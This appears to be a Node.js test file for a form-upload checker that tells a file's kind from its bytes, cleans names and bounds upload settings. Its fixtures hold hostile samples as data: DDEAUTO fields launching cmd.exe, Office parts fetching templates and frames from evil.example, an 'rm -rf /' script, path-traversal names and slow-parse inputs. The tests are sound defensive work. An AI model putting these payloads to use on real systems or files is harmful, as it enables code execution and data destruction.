// What a visitor may attach to a form, alone (forms/files.mjs): the kind is told from the bytes, a name never reaches a
// path, and the config only takes kinds Markstage can check.
import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { DEFAULT_ACCEPT, FILE_TYPES, dispositionOf, fileBase, fileWords, sizeWords, sniffFile } from '../src/forms/files.mjs';
import { formsOf } from '../src/forms/config.mjs';
import { SAMPLES, makeZip } from './forms-files-support.mjs';

const xml = Buffer.from('<x/>');
const fail = (m) => {
  throw new Error(m);
};

describe('the kind of a file, from its bytes', () => {
  test('every accepted kind is recognised (the planned archive and old Office kinds only when a list names them)', () => {
    for (const [type, make] of Object.entries(SAMPLES)) assert.equal(sniffFile(make(), { accept: Object.keys(FILE_TYPES) }).type, type, type);
    for (const type of ['zip', 'doc', 'xls']) assert.equal(sniffFile(SAMPLES[type]()).type, null, `${type} is not available to a form`);
    assert.deepEqual(Object.keys(SAMPLES).sort(), Object.keys(FILE_TYPES).sort(), 'a sample for every kind');
  });

  test('threat: what a name or a Content-Type claims does not matter, only the bytes: a script, a page, a program or a picture of markup is refused', () => {
    const refused = {
      'an HTML page': Buffer.from('<!doctype html><script>alert(1)</script>'),
      'an SVG picture': Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'),
      'a Windows program': Buffer.concat([Buffer.from('MZ'), Buffer.alloc(100)]),
      'a Linux program': Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46]), Buffer.alloc(100)]),
      'a shell script with a control character': Buffer.from('#!/bin/sh\x1b[31m\nrm -rf /\n'),
      'bytes that are not text': Buffer.from([0x80, 0x81, 0x82, 0xfe, 0xff, 0x00, 0x01]),
      'a damaged old Word file (OLE)': Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(100)]),
      empty: Buffer.alloc(0),
    };
    for (const [what, buf] of Object.entries(refused)) assert.equal(sniffFile(buf).type, null, what);
    // a header that is not at the very start is not a PDF (a polyglot)
    assert.equal(sniffFile(Buffer.concat([Buffer.from('<html>'), Buffer.from('%PDF-1.4\n')])).type, null);
    // text with a NUL is not text
    assert.equal(sniffFile(Buffer.from('hello\0world')).type, null);
  });

  test('threat: an archive is not a document; a document with macros, ActiveX or a program inside is refused with a reason', () => {
    // a plain zip is not a document; zips are not available to a form yet (forms/files.mjs PLANNED_KINDS)
    assert.deepEqual(sniffFile(makeZip({ 'a.txt': Buffer.from('hi'), 'b.txt': Buffer.from('there') })), { type: null, why: 'it is an archive, not a document' }, 'a plain zip');
    assert.ok(!DEFAULT_ACCEPT.includes('zip'));
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'x/y.xml': xml })).type, null, 'office-looking, but no document');
    const macro = sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': xml, 'word/vbaProject.bin': Buffer.from('macro') }));
    assert.deepEqual([macro.type, /macros/.test(macro.why)], [null, true]);
    for (const evil of ['word/embeddings/run.exe', 'word/activeX/activeX1.xml', 'xl/x.js', 'word/../../evil.dll', '/etc/x', 'word/a.vbs']) {
      assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': xml, [evil]: xml })).type, null, evil);
    }
    // a damaged zip is refused, not a crash
    assert.equal(sniffFile(Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.alloc(200, 7)])).type, null);
    assert.equal(sniffFile(makeZip({ '[Content_Types].xml': xml, 'word/document.xml': xml }).subarray(0, 60)).type, null);
  });

  test('threat: what the first check missed: embedded objects, a program under a dot name, a macro under another part name found by what its relationship says, a template or picture fetched from outside', () => {
    const docx = (extra, rels = '') => makeZip({ '[Content_Types].xml': xml, 'word/document.xml': xml, ...(rels ? { 'word/_rels/document.xml.rels': Buffer.from(rels) } : {}), ...extra });
    const rel = (type, target, external = false) => `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${type}" Target="${target}"${external ? ' TargetMode="External"' : ''}/></Relationships>`;
    const T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
    const refusedCases = {
      'an embedded OLE object': docx({ 'word/embeddings/oleObject1.bin': Buffer.from('ole') }),
      'an embeddings folder': docx({ 'word/embeddings/Microsoft_Excel_Sheet1.xlsx': Buffer.from('x') }),
      'a program with a dot name': docx({ 'word/.hidden.exe': Buffer.from('MZ') }),
      'a program with a dot name in a folder': docx({ '.evil/payload.dll': Buffer.from('MZ') }),
      'VBA under another part name (by its relationship)': docx({ 'word/data.xml2': Buffer.from('x') }, rel('http://schemas.microsoft.com/office/2006/relationships/vbaProject', 'data.xml2')),
      'an attached template at another address': docx({}, rel(`${T}/attachedTemplate`, 'https://evil.example/t.dotm', true)),
      'an OLE link': docx({}, rel(`${T}/oleObject`, 'file:///\\\\evil\\share\\x', true)),
      'a frame': docx({}, rel(`${T}/frame`, 'https://evil.example/', true)),
      'a sub-document': docx({}, rel(`${T}/subDocument`, 'https://evil.example/x.docx', true)),
      'a picture fetched from a web address when opened': docx({}, rel(`${T}/image`, 'https://evil.example/pixel.gif', true)),
      'an external workbook link': docx({}, rel(`${T}/externalLink`, 'https://evil.example/x.xlsx', true)),
      'a binary part that is not Office\'s own': docx({ 'word/blob.bin': Buffer.from('x') }),
    };
    for (const [what, buf] of Object.entries(refusedCases)) {
      assert.equal(sniffFile(buf).type, null, what);
    }
    // a hyperlink may leave the file, and Office's own printer settings are fine: an ordinary document is taken
    assert.equal(sniffFile(docx({ 'word/printerSettings/printerSettings1.bin': Buffer.from('x'), 'docProps/thumbnail.jpeg': Buffer.from('x'), 'customXml/item1.xml': xml }, rel(`${T}/hyperlink`, 'https://example.com/', true))).type, 'docx');
    assert.equal(sniffFile(docx({}, rel(`${T}/image`, 'media/image1.png'))).type, 'docx', 'a picture inside the file is fine');
  });

  test('threat: the relationship parts are read as XML, not matched as text: character references, a decoy Type, a > in a value, UTF-16, parts that do not parse, a DDE field', () => {
    const T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
    const wrap = (inner) => `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${inner}</Relationships>`;
    const docx = (relsBytes, extra = {}) => makeZip({ '[Content_Types].xml': xml, 'word/document.xml': xml, 'word/_rels/document.xml.rels': Buffer.isBuffer(relsBytes) ? relsBytes : Buffer.from(relsBytes), ...extra });
    const utf16 = (text, bom = true) => Buffer.concat([bom ? Buffer.from([0xff, 0xfe]) : Buffer.alloc(0), Buffer.from(text, 'utf16le')]);
    const bad = {
      'a character reference in Type and TargetMode': wrap(`<Relationship Id="r1" Type="${T}/attachedTempl&#97;te" Target="https://evil.example/t.dotm" TargetMode="&#69;xternal"/>`),
      'a character reference in the macro type': wrap(`<Relationship Id="r1" Type="http://schemas.microsoft.com/office/2006/relationships/vba&#80;roject" Target="x.bin"/>`),
      'a hex reference': wrap(`<Relationship Id="r1" Type="${T}/&#x6f;leObject" Target="x" TargetMode="External"/>`),
      'a decoy hyperlink Type in an earlier attribute': wrap(`<Relationship Id="r1" Decoy="${T}/hyperlink" Type="${T}/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>`),
      'a > inside an earlier attribute value': wrap(`<Relationship Id="a>b" Type="${T}/oleObject" Target="https://evil.example/x" TargetMode="External"/>`),
      'a prefixed element': `<?xml version="1.0"?><r:Relationships xmlns:r="http://schemas.openxmlformats.org/package/2006/relationships"><r:Relationship Id="1" Type="${T}/frame" Target="https://evil.example/" TargetMode="External"/></r:Relationships>`,
      'UTF-16 with a byte-order mark': utf16(wrap(`<Relationship Id="r1" Type="${T}/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>`)),
      'UTF-16 with no mark (not readable as XML here)': utf16(wrap(`<Relationship Id="r1" Type="${T}/hyperlink" Target="https://example.com/" TargetMode="External"/>`), false),
      'a part that is not well-formed': wrap(`<Relationship Id="r1" Type="${T}/hyperlink" Target="x"`),
      'a part with its own entities': `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e "x">]>${wrap('')}`,
      'not a relationships part at all': '<html><body>hi</body></html>',
    };
    for (const [what, rels] of Object.entries(bad)) assert.equal(sniffFile(docx(rels)).type, null, what);
    // the same parts, plain, are taken: a hyperlink out, a picture in, and a UTF-16 part that is only a hyperlink
    assert.equal(sniffFile(docx(wrap(`<Relationship Id="r1" Type="${T}/hyperlink" Target="https://example.com/" TargetMode="External"/><Relationship Id="r2" Type="${T}/image" Target="media/i.png"/>`))).type, 'docx');
    assert.equal(sniffFile(docx(utf16(wrap(`<Relationship Id="r1" Type="${T}/hyperlink" Target="https://example.com/" TargetMode="External"/>`)))).type, 'docx');
    // a DDE field in the document
    const field = (instr) => Buffer.from(`<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:instrText xml:space="preserve">${instr}</w:instrText></w:r></w:p></w:body></w:document>`);
    for (const instr of [' DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc.exe" ', ' DDE "cmd" "/c calc" ']) assert.equal(sniffFile(docx(wrap(''), { 'word/document.xml': field(instr) })).type, null, instr);
    assert.equal(sniffFile(docx(wrap(''), { 'word/document.xml': field(' PAGE ') })).type, 'docx');
    assert.match(sniffFile(docx(wrap(''), { 'word/document.xml': field(' DDEAUTO x ') })).why, /DDE field/);
  });

  test('threat: a DDE field is found however it is written: split across runs, as character references, in a simple field, in any case', () => {
    const doc = (body) => Buffer.from(`<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`);
    const T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
    const make = (document) => makeZip({ '[Content_Types].xml': xml, 'word/document.xml': document, 'word/_rels/document.xml.rels': Buffer.from(`<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r" Type="${T}/hyperlink" Target="x" TargetMode="External"/></Relationships>`) });
    const run = (t) => `<w:r><w:instrText xml:space="preserve">${t}</w:instrText></w:r>`;
    const field = (...runs) => `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>${runs.map(run).join('')}<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`;
    const bad = {
      'DDEAUTO': field(' DDEAUTO c:\\cmd.exe "/k calc" '),
      'DDE': field(' DDE "cmd" "/c calc" '),
      'split across runs': field(' DD', 'EAUTO cmd '),
      'split three ways': field('D', 'D', 'E "x" "y"'),
      'lower case': field(' ddeauto cmd '),
      'a decimal reference': field(' &#68;DE "cmd" '),
      'hex references': field(' &#x44;&#x44;&#x45;AUTO cmd '),
      'a prefix other than w:': field('x').replace(/w:/g, 'q:').replace('>x<', '> DDEAUTO cmd <'),
      'a simple field': '<w:p><w:fldSimple w:instr=" DDEAUTO cmd /c calc "><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>',
      'a simple field in single quotes': "<w:p><w:fldSimple w:instr=' DDE x y '/></w:p>",
      // a ">" is legal inside an attribute value: the tag does not end there
      'a simple field with "> nul" in its instr': '<w:p><w:fldSimple w:instr="DDEAUTO c:\\windows\\system32\\cmd.exe &quot;/k calc > nul&quot;"/></w:p>',
      'a ">" in an earlier attribute': '<w:p><w:fldSimple w:dirty="a>b" w:instr="DDEAUTO x y"/></w:p>',
      'single quotes with a ">"': "<w:p><w:fldSimple w:instr='DDE cmd \"/c calc > nul\"'/></w:p>",
      // a simple field inside a complex one never wipes out the instruction gathered so far
      'a simple field nested after the instruction': `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>${run(' DDEAUTO c:\\x calc ')}<w:fldSimple w:instr="PAGE"/><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
      // a comment or processing instruction with an odd quote does not hide what follows it
      'apostrophes in comments around the field': `<!-- don't -->${field(' DDEAUTO c:\\x calc ')}<!-- it's -->`,
      'quotes in processing instructions around the field': `<?x a" ?>${field(' DDEAUTO c:\\x calc ')}<?x " ?>`,
      // a value is never searched for attribute names
      'an instr= inside another attribute': `<w:p><w:fldSimple w14:x=" instr='PAGE'" w:instr="DDEAUTO c:\\x calc"/></w:p>`,
      // a nested field with its own instruction between DD and EAUTO
      'DD, a nested field with an instruction, EAUTO': `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>${run(' DD')}<w:r><w:fldChar w:fldCharType="begin"/></w:r>${run('QUOTE ""')}<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>${run('EAUTO cmd ')}<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
      // every instr in a tag counts, whatever its prefix; fldCharType values that disagree are refused
      'a foreign instr before the w: one': `<w:p><w:fldSimple x:instr="PAGE" w:instr="DDEAUTO c:\\x calc"/></w:p>`,
      'a fldChar that says both end and begin': `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>${run(' DD')}<w:r><w:fldChar x:fldCharType="end" w:fldCharType="begin"/></w:r>${run('QUOTE ""')}<w:r><w:fldChar w:fldCharType="end"/></w:r>${run('EAUTO cmd ')}<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
      // a <! that is not a comment (a DOCTYPE with an entity, a stray declaration) is never in a Word part
      'a DOCTYPE with an entity': `<!DOCTYPE w [<!ENTITY e "DDEAUTO">]><w:p>${run('&e; cmd')}</w:p>`,
      'a stray declaration with a quote': `<!x '>${field(' DDEAUTO cmd ')}<!x '>`,
      'DD, an empty nested field, EAUTO': `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>${run(' DD')}<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>${run('EAUTO cmd ')}<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    };
    for (const [what, body] of Object.entries(bad)) assert.equal(sniffFile(make(doc(body))).type, null, what);
    // ordinary fields, and the letters D D E inside other words, are fine
    for (const body of [field(' PAGE '), field(' TOC \\o "1-3" '), field(' MERGEFIELD Teddy '), field(' HYPERLINK "https://example.com/" '), '<w:p><w:fldSimple w:instr=" DATE \\@ "d MMMM" "><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>', field(' ADDRESSEE ', ' DDEX '), `<w:p><w:r><w:t>DDEAUTO is only text here</w:t></w:r></w:p>`]) assert.equal(sniffFile(make(doc(body))).type, 'docx', body.slice(0, 80));
    // a part that is not plain tags is a refusal, not a pass
    assert.equal(sniffFile(make(Buffer.from('<w:document><w:p><w:r><w:instrText'))).type, null, 'a tag with no end');
    assert.equal(sniffFile(make(doc('<![CDATA[ DDE ]]>'))).type, null);
  });

  test('threat: a 16 MB part built to be slow for a pattern (an unclosed tag, tags with no end, runs of D, a million fields) is read in a fraction of a second', () => {
    const T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
    const make = (document) => makeZip({ '[Content_Types].xml': xml, 'word/document.xml': document, 'word/_rels/document.xml.rels': Buffer.from(`<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r" Type="${T}/hyperlink" Target="x" TargetMode="External"/></Relationships>`) });
    const MB16 = 16 * 1024 * 1024;
    const rep = (unit) => Buffer.from(unit.repeat(Math.ceil(MB16 / unit.length)).slice(0, MB16));
    const cases = {
      'instrText tags with no end': rep('<w:instrText '),
      'instrText tags that close at once': rep('<w:instrText/>'),
      'open tags and one DDE at the very end': Buffer.concat([rep('<w:instrText>D'), Buffer.from(' DDE x')]),
      'a field per few bytes': rep('<w:fldChar/>'),
      'many fldSimple with instr and no value': rep('<w:fldSimple instr instr= instr=" '),
      'angle brackets': rep('<'),
      'empty tags': rep('<>'),
      'text with no tags': rep('DDEAUTO '),
    };
    for (const [what, part] of Object.entries(cases)) {
      const zip = make(part);
      const t0 = process.hrtime.bigint();
      const r = sniffFile(zip);
      const took = Number(process.hrtime.bigint() - t0) / 1e6;
      assert.ok(took < 1500, `${what}: ${Math.round(took)} ms`);
      assert.ok(r.type === null || r.type === 'docx', what);
    }
    // the one that found a DDE at the end of a long run of text is refused, not skipped
    assert.equal(sniffFile(make(Buffer.concat([rep('<w:p><w:r><w:instrText>D'), Buffer.from(' DDE x</w:instrText></w:r></w:p>')]))).type, null);
  });

  test('plain text may hold any UTF-8 text, tabs and line breaks, and a BOM', () => {
    assert.equal(sniffFile(Buffer.from('Résumé\t日本語\r\nline 2\n')).type, 'txt');
    assert.equal(sniffFile(Buffer.from('﻿hello')).type, 'txt');
  });
});

describe('the name, which is only ever a label', () => {
  test('threat: folders, dots, control and direction-changing characters, reserved characters and a long name become a plain label', () => {
    const cases = [
      ['brief.pdf', 'brief'],
      ['../../../etc/passwd', 'passwd'],
      ['..\\..\\Windows\\system32\\cmd.exe', 'cmd'],
      ['/abs/path/report.final.docx', 'report.final'],
      ['.htaccess', 'htaccess'],
      ['..', 'attachment'],
      ['', 'attachment'],
      [null, 'attachment'],
      ['a\0b\r\nc.pdf', 'abc'],
      ['invoice‮fdp.exe', 'invoicefdp'],
      ['<script>alert(1)</script>.pdf', 'script'],
      ['my   spaced    name.pdf', 'my spaced name'],
      ['x'.repeat(200) + '.pdf', 'x'.repeat(60)],
      ['Résumé final.pdf', 'Résumé final'],
      ['a;b&c`d$e%f.pdf', 'abcdef'],
    ];
    for (const [input, want] of cases) assert.equal(fileBase(input), want, JSON.stringify(input));
  });

  test('the words kept for a file and the download header: the extension comes from the bytes, never from the name', () => {
    assert.equal(fileWords('brief', 'pdf', 41), 'brief.pdf (PDF, 41 B)');
    assert.equal(sizeWords(1536), '2 KB');
    assert.equal(sizeWords(1.2 * 1024 * 1024), '1.2 MB');
    assert.equal(dispositionOf('brief.pdf'), `attachment; filename="brief.pdf"; filename*=UTF-8''brief.pdf`);
    // a name cannot break out of the header
    const d = dispositionOf('a"b\r\nSet-Cookie: x=1.pdf');
    assert.ok(!/[\r\n]/.test(d));
    assert.match(d, /^attachment; filename="a_b__Set-Cookie: x=1\.pdf"; filename\*=UTF-8''/);
    assert.match(dispositionOf('Résumé.pdf'), /filename="R_sum_\.pdf"; filename\*=UTF-8''R%C3%A9sum%C3%A9\.pdf$/);
  });
});

describe('config: a file field', () => {
  const form = (field, extra = {}) => ({ c: { fields: { name: {}, email: { type: 'email' }, brief: field }, ...extra } });
  test('defaults: documents and pictures, 5 MB, optional; an explicit list and size', () => {
    const f = formsOf(form({ type: 'file', label: 'Brief' }), fail).c.fields.find((x) => x.key === 'brief');
    assert.deepEqual([f.type, f.accept, f.maxBytes, f.required], ['file', DEFAULT_ACCEPT, 5 * 1024 * 1024, false]);
    const g = formsOf(form({ type: 'file', accept: ['pdf', 'png'], maxBytes: 1000, required: true }), fail).c.fields.find((x) => x.key === 'brief');
    assert.deepEqual([g.accept, g.maxBytes, g.required], [['pdf', 'png'], 1000, true]);
    assert.equal(formsOf(form({ type: 'file' }), fail).c.fileDayMB, 200);
    assert.equal(formsOf(form({ type: 'file' }, { fileDayMB: 50 }), fail).c.fileDayMB, 50);
  });

  test('threat: only kinds Markstage can check; SVG, HTML, programs and "anything" are refused; sizes are bounded', () => {
    for (const bad of [['svg'], ['html'], ['exe'], ['*'], ['pdf', 'rar'], 'pdf', [], ['application/pdf']]) assert.throws(() => formsOf(form({ type: 'file', accept: bad }), fail), /accept/, JSON.stringify(bad));
    for (const bad of [0, -1, 1.5, 26 * 1024 * 1024, '5MB']) assert.throws(() => formsOf(form({ type: 'file', maxBytes: bad }), fail), /maxBytes/, String(bad));
    assert.equal(formsOf(form({ type: 'file', maxBytes: 25 * 1024 * 1024 }), fail).c.fields[2].maxBytes, 25 * 1024 * 1024);
    for (const bad of [0, 'x', 100001]) assert.throws(() => formsOf(form({ type: 'file' }, { fileDayMB: bad }), fail), /fileDayMB/);
    assert.throws(() => formsOf({ c: { fields: { name: {}, ...Object.fromEntries(Array.from({ length: 6 }, (_, i) => [`f${i}`, { type: 'file' }])) } } }, fail), /at most 5 file fields/);
  });

  test('a file is never the sender\'s name, email or service, nor a number to send to a CRM; accept means nothing to other types', () => {
    assert.throws(() => formsOf({ c: { fields: { name: { type: 'file' }, email: { type: 'email' } } } }, fail), /name/);
    assert.throws(() => formsOf({ c: { fields: { name: {}, email: { type: 'email' }, brief: { type: 'file' } }, service: 'brief' } }, fail), /service/);
    assert.throws(() => formsOf(form({ type: 'text', accept: ['pdf'] }), fail), /accept/);
    assert.throws(() => formsOf(form({ type: 'text', maxBytes: 100 }), fail), /maxBytes/);
  });
});
